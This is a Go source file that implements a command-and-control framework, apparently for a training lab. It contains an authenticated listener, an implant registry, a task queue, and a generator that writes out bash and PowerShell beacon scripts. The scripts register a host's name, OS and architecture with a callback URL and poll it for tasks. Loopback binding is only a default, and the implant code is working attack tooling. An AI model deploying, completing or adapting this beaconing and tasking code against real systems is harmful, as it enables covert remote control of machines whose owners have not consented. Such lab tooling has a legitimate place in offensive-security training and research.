// Package c2 implements a small authenticated command-and-control listener,
// implant registry and tasking queue used by the native C2 & Payload Lab.
// Listeners bind loopback by default and never execute payloads themselves.
package c2

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"strings"
	"sync"
	"time"
)

// Egress modes supported by a listener.
const (
	EgressDirect = "direct"
	EgressProxy  = "proxy"
	EgressTunnel = "tunnel"
)

// ValidateEgressMode returns an error for unknown modes.
func ValidateEgressMode(mode string) error {
	switch mode {
	case EgressDirect, EgressProxy, EgressTunnel:
		return nil
	default:
		return fmt.Errorf("unsupported egress mode %q", mode)
	}
}

// Implant is one registered agent.
type Implant struct {
	ID         string         `json:"implant_id"`
	Hostname   string         `json:"hostname"`
	OS         string         `json:"os"`
	Arch       string         `json:"arch"`
	Status     string         `json:"status"`
	LastSeen   time.Time      `json:"last_seen"`
	Registered time.Time      `json:"registered_at"`
	Metadata   map[string]any `json:"metadata,omitempty"`
}

// Task is one queued command for an implant.
type Task struct {
	ID         int64      `json:"id"`
	ImplantID  string     `json:"implant_id"`
	Command    string     `json:"command"`
	Args       string     `json:"args,omitempty"`
	Status     string     `json:"status"`
	Output     string     `json:"output,omitempty"`
	CreatedAt  time.Time  `json:"created_at"`
	Dispatched *time.Time `json:"dispatched_at,omitempty"`
	Completed  *time.Time `json:"completed_at,omitempty"`
}

// Listener is a loopback-bound authenticated HTTP C2 endpoint.
type Listener struct {
	Addr     string
	Token    string
	Mode     string
	TaskID   int64
	server   *http.Server
	ln       net.Listener
	mu       sync.Mutex
	implants map[string]*Implant
	tasks    []*Task
	nextID   int64
}

// NewListener creates a listener; bindAddr defaults to 127.0.0.1:0.
func NewListener(bindAddr, token, mode string) (*Listener, error) {
	if err := ValidateEgressMode(mode); err != nil {
		return nil, err
	}
	if strings.TrimSpace(bindAddr) == "" {
		bindAddr = "127.0.0.1:0"
	}
	if strings.TrimSpace(token) == "" {
		token = randomToken()
	}
	return &Listener{
		Addr: bindAddr, Token: token, Mode: mode,
		implants: map[string]*Implant{}, nextID: 1,
	}, nil
}

func randomToken() string {
	var b [24]byte
	_, _ = rand.Read(b[:])
	return hex.EncodeToString(b[:])
}

// Start binds the listener and serves until Shutdown/Close.
func (l *Listener) Start() (string, error) {
	ln, err := net.Listen("tcp", l.Addr)
	if err != nil {
		return "", err
	}
	l.ln = ln
	mux := http.NewServeMux()
	mux.HandleFunc("POST /register", l.handleRegister)
	mux.HandleFunc("POST /heartbeat", l.handleHeartbeat)
	mux.HandleFunc("GET /task", l.handleTask)
	mux.HandleFunc("POST /result", l.handleResult)
	l.server = &http.Server{Handler: mux, ReadHeaderTimeout: 10 * time.Second}
	go func() { _ = l.server.Serve(ln) }()
	return ln.Addr().String(), nil
}

// URL returns the listener base URL once started.
func (l *Listener) URL() string {
	if l.ln == nil {
		return ""
	}
	return "http://" + l.ln.Addr().String()
}

// Close stops the listener.
func (l *Listener) Close() error {
	if l.server == nil {
		return nil
	}
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	return l.server.Shutdown(ctx)
}

func (l *Listener) authorized(r *http.Request) bool {
	got := r.Header.Get("X-C2-Token")
	if got == "" {
		got = strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
	}
	return subtle.ConstantTimeCompare([]byte(got), []byte(l.Token)) == 1
}

func (l *Listener) handleRegister(w http.ResponseWriter, r *http.Request) {
	if !l.authorized(r) {
		http.Error(w, "unauthorized", http.StatusUnauthorized)
		return
	}
	var req struct {
		ImplantID string         `json:"implant_id"`
		Hostname  string         `json:"hostname"`
		OS        string         `json:"os"`
		Arch      string         `json:"arch"`
		Metadata  map[string]any `json:"metadata"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	if strings.TrimSpace(req.ImplantID) == "" {
		http.Error(w, "implant_id required", http.StatusBadRequest)
		return
	}
	now := time.Now().UTC()
	l.mu.Lock()
	im, ok := l.implants[req.ImplantID]
	if !ok {
		im = &Implant{ID: req.ImplantID, Registered: now}
		l.implants[req.ImplantID] = im
	}
	im.Hostname, im.OS, im.Arch, im.Metadata = req.Hostname, req.OS, req.Arch, req.Metadata
	im.Status, im.LastSeen = "active", now
	l.mu.Unlock()
	writeJSON(w, map[string]any{"implant_id": im.ID, "status": im.Status})
}

func (l *Listener) handleHeartbeat(w http.ResponseWriter, r *http.Request) {
	if !l.authorized(r) {
		http.Error(w, "unauthorized", http.StatusUnauthorized)
		return
	}
	var req struct {
		ImplantID string `json:"implant_id"`
	}
	_ = json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&req)
	l.mu.Lock()
	im, ok := l.implants[req.ImplantID]
	if ok {
		im.LastSeen = time.Now().UTC()
		im.Status = "active"
	}
	l.mu.Unlock()
	if !ok {
		http.Error(w, "unknown implant", http.StatusNotFound)
		return
	}
	writeJSON(w, map[string]any{"ok": true})
}

func (l *Listener) handleTask(w http.ResponseWriter, r *http.Request) {
	if !l.authorized(r) {
		http.Error(w, "unauthorized", http.StatusUnauthorized)
		return
	}
	id := r.URL.Query().Get("implant_id")
	l.mu.Lock()
	defer l.mu.Unlock()
	if im, ok := l.implants[id]; ok {
		im.LastSeen = time.Now().UTC()
	}
	for _, t := range l.tasks {
		if t.ImplantID != id || t.Status != "queued" {
			continue
		}
		now := time.Now().UTC()
		t.Status, t.Dispatched = "dispatched", &now
		writeJSON(w, t)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

func (l *Listener) handleResult(w http.ResponseWriter, r *http.Request) {
	if !l.authorized(r) {
		http.Error(w, "unauthorized", http.StatusUnauthorized)
		return
	}
	var req struct {
		ID        int64  `json:"id"`
		ImplantID string `json:"implant_id"`
		Output    string `json:"output"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 4<<20)).Decode(&req); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	for _, t := range l.tasks {
		if t.ID == req.ID && (req.ImplantID == "" || t.ImplantID == req.ImplantID) {
			now := time.Now().UTC()
			t.Output, t.Status, t.Completed = req.Output, "completed", &now
			if im, ok := l.implants[t.ImplantID]; ok {
				im.LastSeen = now
			}
			writeJSON(w, map[string]any{"ok": true})
			return
		}
	}
	http.Error(w, "unknown task", http.StatusNotFound)
}

// QueueTask enqueues one command for an implant.
func (l *Listener) QueueTask(implantID, command, args string) (*Task, error) {
	if strings.TrimSpace(implantID) == "" || strings.TrimSpace(command) == "" {
		return nil, errors.New("implant_id and command are required")
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	t := &Task{ID: l.nextID, ImplantID: implantID, Command: command, Args: args, Status: "queued", CreatedAt: time.Now().UTC()}
	l.nextID++
	l.tasks = append(l.tasks, t)
	cp := *t
	return &cp, nil
}

// Implants lists registered implants.
func (l *Listener) Implants() []Implant {
	l.mu.Lock()
	defer l.mu.Unlock()
	out := make([]Implant, 0, len(l.implants))
	for _, im := range l.implants {
		out = append(out, *im)
	}
	return out
}

// Tasks lists queued and completed tasks.
func (l *Listener) Tasks() []Task {
	l.mu.Lock()
	defer l.mu.Unlock()
	out := make([]Task, 0, len(l.tasks))
	for _, t := range l.tasks {
		out = append(out, *t)
	}
	return out
}

// PayloadSpec describes a generated implant artifact without executing it.
type PayloadSpec struct {
	ImplantID string `json:"implant_id"`
	Platform  string `json:"platform"` // linux|windows|darwin|bash|powershell
	Callback  string `json:"callback_url"`
	Interval  int    `json:"interval_seconds"`
}

// PayloadArtifact is generated payload metadata with a content hash.
type PayloadArtifact struct {
	Spec   PayloadSpec `json:"spec"`
	Script string      `json:"script"`
	SHA256 string      `json:"sha256"`
}

// GeneratePayload renders a minimal beacon script and hashes it. It records no
// secret; the callback URL and token are supplied by the operator.
func GeneratePayload(spec PayloadSpec, token string) (*PayloadArtifact, error) {
	if strings.TrimSpace(spec.Callback) == "" {
		return nil, errors.New("callback_url is required")
	}
	if spec.Interval <= 0 {
		spec.Interval = 30
	}
	if spec.Platform == "" {
		spec.Platform = "bash"
	}
	var script string
	switch spec.Platform {
	case "bash", "linux", "darwin":
		script = fmt.Sprintf(`#!/usr/bin/env bash
set -euo pipefail
C2=%q
TOKEN=%q
ID=%q
curl -sS -H "X-C2-Token: $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"implant_id\":\"$ID\",\"hostname\":\"$(hostname)\",\"os\":\"$(uname -s)\",\"arch\":\"$(uname -m)\"}" "$C2/register" >/dev/null
while true; do
  curl -sS -H "X-C2-Token: $TOKEN" "$C2/task?implant_id=$ID" >/tmp/c2_task.$$ || true
  sleep %d
done
`, spec.Callback, token, spec.ImplantID, spec.Interval)
	case "windows", "powershell":
		script = fmt.Sprintf(`$C2=%q; $Token=%q; $Id=%q
Invoke-RestMethod -Method Post -Uri "$C2/register" -Headers @{"X-C2-Token"=$Token} -ContentType "application/json" -Body (@{implant_id=$Id;hostname=$env:COMPUTERNAME;os="windows";arch=$env:PROCESSOR_ARCHITECTURE}|ConvertTo-Json)
while ($true) { Invoke-RestMethod -Uri "$C2/task?implant_id=$Id" -Headers @{"X-C2-Token"=$Token}; Start-Sleep -Seconds %d }
`, spec.Callback, token, spec.ImplantID, spec.Interval)
	default:
		return nil, fmt.Errorf("unsupported platform %q", spec.Platform)
	}
	sum := sha256.Sum256([]byte(script))
	return &PayloadArtifact{Spec: spec, Script: script, SHA256: hex.EncodeToString(sum[:])}, nil
}

func writeJSON(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(v)
}
